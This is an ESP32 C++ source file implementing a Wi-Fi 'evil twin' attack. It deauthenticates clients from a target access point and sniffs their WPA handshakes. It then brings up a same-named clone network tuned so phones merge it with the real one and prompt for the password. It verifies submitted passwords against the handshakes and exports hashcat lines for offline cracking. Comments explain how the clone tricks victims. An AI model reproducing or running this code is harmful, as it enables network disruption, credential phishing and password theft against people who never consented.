#include "eviltwin.h"
#include "config.h"
#include "handshake.h"
#include "net_raw.h"
#include "portal.h"
#include <WiFi.h>
#include "esp_wifi.h"
#include <LittleFS.h>

#define EVIDENCE_FILE "/evidence.log"
#define ET_CAPTURE_TIMEOUT_MS 60000UL
#define EV_MAX 16

// evidence result codes: reuse VerifyResult (0 correct, 1 wrong, 2 no-hs),
// plus RES_CAPTURED for "handshake captured, no candidate checked yet".
#define RES_CAPTURED 3

static EtPhase s_phase = ET_IDLE;
static String  s_bssid, s_ssid;
static uint8_t s_bssidBytes[6] = {0};        // target (real AP) BSSID, for capture filter
static uint8_t s_ch = 1;
static bool    s_capStarted = false;
static bool    s_cleanedUp = false;
static uint32_t s_capUntil = 0;

struct EvRow { uint32_t t; char mac[18]; Handshake hs; uint8_t res; };
static EvRow s_rows[EV_MAX];
static int   s_rowN = 0;

// ---- helpers ----
static const char* resStr(uint8_t r) {
  if (r == VERIFY_CORRECT) return "correct";
  if (r == VERIFY_WRONG)   return "wrong";
  if (r == RES_CAPTURED)   return "captured";
  return "unverified";
}

static String macStr(const uint8_t m[6]) {
  char b[18];
  snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
  return String(b);
}

static String csvField(const char* v) {
  String s(v);
  if (s.indexOf(',') < 0 && s.indexOf('"') < 0 && s.indexOf('\n') < 0) return s;
  s.replace("\"", "\"\"");
  return "\"" + s + "\"";
}

static void appendHex(String& o, const uint8_t* b, size_t n) {
  static const char* H = "0123456789abcdef";
  for (size_t i = 0; i < n; i++) { o += H[b[i] >> 4]; o += H[b[i] & 0xf]; }
}

// ---- evidence ----
// Add (or refresh) one victim's captured handshake, deduplicated by MAC.
void etOnHandshake(const Handshake& hs) {
  if (!hs.valid) return;
  String mac = macStr(hs.staMac);
  for (int i = 0; i < s_rowN; i++) {
    if (mac.equalsIgnoreCase(s_rows[i].mac)) {     // already have this victim
      s_rows[i].hs = hs;                            // keep the freshest handshake
      return;
    }
  }
  if (s_rowN >= EV_MAX) return;
  EvRow& r = s_rows[s_rowN++];
  r.t = millis();
  strlcpy(r.mac, mac.c_str(), sizeof(r.mac));
  r.hs = hs;
  r.res = RES_CAPTURED;
  if (LittleFS.begin(true)) {
    File f = LittleFS.open(EVIDENCE_FILE, FILE_APPEND);
    if (f) { f.printf("%lu\t%s\tcaptured\n", (unsigned long)millis(), mac.c_str()); f.close(); }
  }
}

int etVerify(const String& candidate) {
  int correct = 0;
  for (int i = 0; i < s_rowN; i++) {
    VerifyResult v = wpaVerify(candidate.c_str(), s_ssid.c_str(), s_rows[i].hs);
    s_rows[i].res = (uint8_t)v;
    if (v == VERIFY_CORRECT) correct++;
  }
  if (correct > 0) s_phase = ET_FINISH;
  return correct;
}

// ---- public API ----
bool etStart(const String& bssid, const String& ssid, uint8_t ch) {
  uint8_t mac[6];
  if (!parseMac(bssid, mac)) return false;
  if (ch == 0 || ch > 14) return false;
  if (ssid.length() == 0 || ssid.length() > 32) return false;
  if (s_phase != ET_IDLE) {          // tear down any previous run first
    deauthStop();
    esp_wifi_set_promiscuous(false);
  }
  s_bssid = bssid;
  memcpy(s_bssidBytes, mac, 6);
  s_ssid = ssid;
  s_ch = ch;
  s_capStarted = false;
  s_cleanedUp = false;
  s_phase = ET_CAPTURE;
  hsReset();
  hsSetTarget(s_bssidBytes);          // capture only the real target AP's handshake
  return true;
}

EtPhase etPhase() { return s_phase; }

static void restoreControlAp() {
  WiFi.softAPdisconnect(false);
  WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
  if (strlen(AP_PASS_DEFAULT) >= 8) WiFi.softAP(AP_SSID_DEFAULT, AP_PASS_DEFAULT, AP_CHANNEL);
  else                              WiFi.softAP(AP_SSID_DEFAULT);
}

void etStop() {
  deauthStop();
  deauthSetInterval(100);                 // restore default rate for standalone deauth
  esp_wifi_set_promiscuous(false);
  restoreControlAp();                     // we raised the WPA2 clone directly, not via portal
  s_phase = ET_IDLE;
}

// ---- JSON / CSV / hc22000 ----
static const char* phaseStr() {
  switch (s_phase) {
    case ET_CAPTURE: return "capture";
    case ET_TWIN:    return "twin";
    case ET_FINISH:  return "finish";
    default:         return "idle";
  }
}

String etStatusJson() {
  String o = "{";
  o += "\"phase\":\"" + String(phaseStr()) + "\",";
  o += "\"ssid\":\"" + s_ssid + "\",";
  o += "\"bssid\":\"" + s_bssid + "\",";
  o += "\"ch\":" + String(s_ch) + ",";
  o += "\"clonePsk\":\"" ET_CLONE_PSK "\",";
  o += "\"victims\":" + String(s_rowN) + ",";
  o += "\"running\":" + String(s_phase != ET_IDLE ? "true" : "false");
  o += "}";
  return o;
}

String etEvidenceJson() {
  String o = "{\"count\":" + String(s_rowN) + ",\"rows\":[";
  for (int i = 0; i < s_rowN; i++) {
    if (i) o += ",";
    o += "{\"t\":" + String(s_rows[i].t);
    o += ",\"mac\":\"" + String(s_rows[i].mac) + "\"";
    o += ",\"handshake\":true";
    o += ",\"result\":\"" + String(resStr(s_rows[i].res)) + "\"}";
  }
  o += "]}";
  return o;
}

size_t etEvidenceCsv(char* out, size_t cap) {
  if (cap == 0) return 0;
  String o = "time_ms,sta_mac,handshake,result\n";
  for (int i = 0; i < s_rowN; i++) {
    o += String(s_rows[i].t) + "," + csvField(s_rows[i].mac) + ",yes," +
         String(resStr(s_rows[i].res)) + "\n";
  }
  size_t n = o.length();
  if (n > cap - 1) n = cap - 1;
  memcpy(out, o.c_str(), n);
  out[n] = 0;
  return n;
}

// hashcat 22000 (WPA*02) lines, one per captured handshake, for offline cracking.
size_t etEvidenceHc22000(uint8_t* out, size_t cap) {
  if (cap == 0) return 0;
  String o;
  for (int i = 0; i < s_rowN; i++) {
    const Handshake& h = s_rows[i].hs;
    if (!h.valid) continue;
    o += "WPA*02*";
    appendHex(o, h.mic, 16);              o += "*";
    appendHex(o, h.apMac, 6);             o += "*";
    appendHex(o, h.staMac, 6);            o += "*";
    appendHex(o, (const uint8_t*)s_ssid.c_str(), s_ssid.length()); o += "*";
    appendHex(o, h.aNonce, 32);           o += "*";
    // hashcat 22000 wants the EAPOL frame with the MIC field (offset 81, 16 B)
    // zeroed, since that is how the MIC was originally computed.
    uint8_t eapol[256];
    size_t el = h.eapol2Len > sizeof(eapol) ? sizeof(eapol) : h.eapol2Len;
    memcpy(eapol, h.eapol2, el);
    if (el >= 81 + 16) memset(eapol + 81, 0, 16);
    appendHex(o, eapol, el);              o += "*00\n";
  }
  size_t n = o.length();
  if (n > cap - 1) n = cap - 1;
  memcpy(out, o.c_str(), n);
  out[n] = 0;
  return n;
}

void etEvidenceClear() {
  s_rowN = 0;
  if (LittleFS.begin(true)) LittleFS.remove(EVIDENCE_FILE);
}

// ---- phase/radio state machine (hardware; exercised in live integration) ----
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t) {
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  hsFeed(p->payload, p->rx_ctrl.sig_len);
}

static void startCapture() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(snifferCb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(s_ch, WIFI_SECOND_CHAN_NONE);
  deauthSetInterval(0);                        // aggressive: no clone yet, force reconnects
  deauthStart(s_bssid, s_ch, "", 0);          // broadcast, no time limit
  s_capUntil = millis() + ET_CAPTURE_TIMEOUT_MS;
}

static void enterTwin() {
  // WPA2 clone with the SAME SSID: the phone shows its native password prompt
  // and merges the clone with the (deauthed) real AP into one list entry.
  esp_wifi_set_promiscuous(false);
  WiFi.softAPdisconnect(false);
  WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
  // Clone on the target channel in WPA/WPA2-mixed mode ("WPA1 WPA2") so its
  // security matches the real AP: a WPA2-only clone differs in security from a
  // WPA/WPA2 network, so the phone lists it as a SEPARATE second "Mostbyte_IoT";
  // matching the mode merges both into one Wi-Fi entry that leads to the clone.
  // Auth mode is set at creation (not via a post-hoc reconfig, which would
  // disrupt the promiscuous handshake capture).
  WiFi.softAP(s_ssid.c_str(), ET_CLONE_PSK, s_ch, 0, 4, false, WIFI_AUTH_WPA_WPA2_PSK);
  delay(100);
  esp_wifi_set_channel(s_ch, WIFI_SECOND_CHAN_NONE);
  hsReset();                                   // capture fresh per-victim handshakes
  hsSetTarget(s_bssidBytes);                    // keep filtering to the real target AP
  esp_wifi_set_promiscuous_rx_cb(snifferCb);
  esp_wifi_set_promiscuous(true);
  deauthSetInterval(120);                      // gentle: leave airtime for the clone
  deauthStart(s_bssid, s_ch, "", 0);          // keep clients off the real AP
  s_phase = ET_TWIN;
}

// Log a completed handshake only if it belongs to the TARGET real AP. The
// ANonce (real AP's M1) and the SNonce/MIC (a client's M2) are both received
// over the air when a deauthed client reconnects, so the pair is verifiable and
// crackable. The ESP32 cannot capture its own softAP's M1, so the clone is a
// social-engineering / SSID-merge layer, never the capture source.
static void captureTick() {
  if (!hsHave()) return;
  if (memcmp(hsGet().apMac, s_bssidBytes, 6) == 0) etOnHandshake(hsGet());
  hsReset();                                   // ready for the next client
}

void etTick() {
  if (s_phase == ET_CAPTURE) {
    if (!s_capStarted) { startCapture(); s_capStarted = true; }
    captureTick();
    if (s_capUntil && millis() > s_capUntil) enterTwin();   // clone up after the kick window
  } else if (s_phase == ET_TWIN) {
    captureTick();
  } else if (s_phase == ET_FINISH) {
    if (!s_cleanedUp) { deauthStop(); s_cleanedUp = true; }
  }
}

#ifdef PIO_UNIT_TESTING
void etSetPhaseForTest(EtPhase p) { s_phase = p; }
#endif
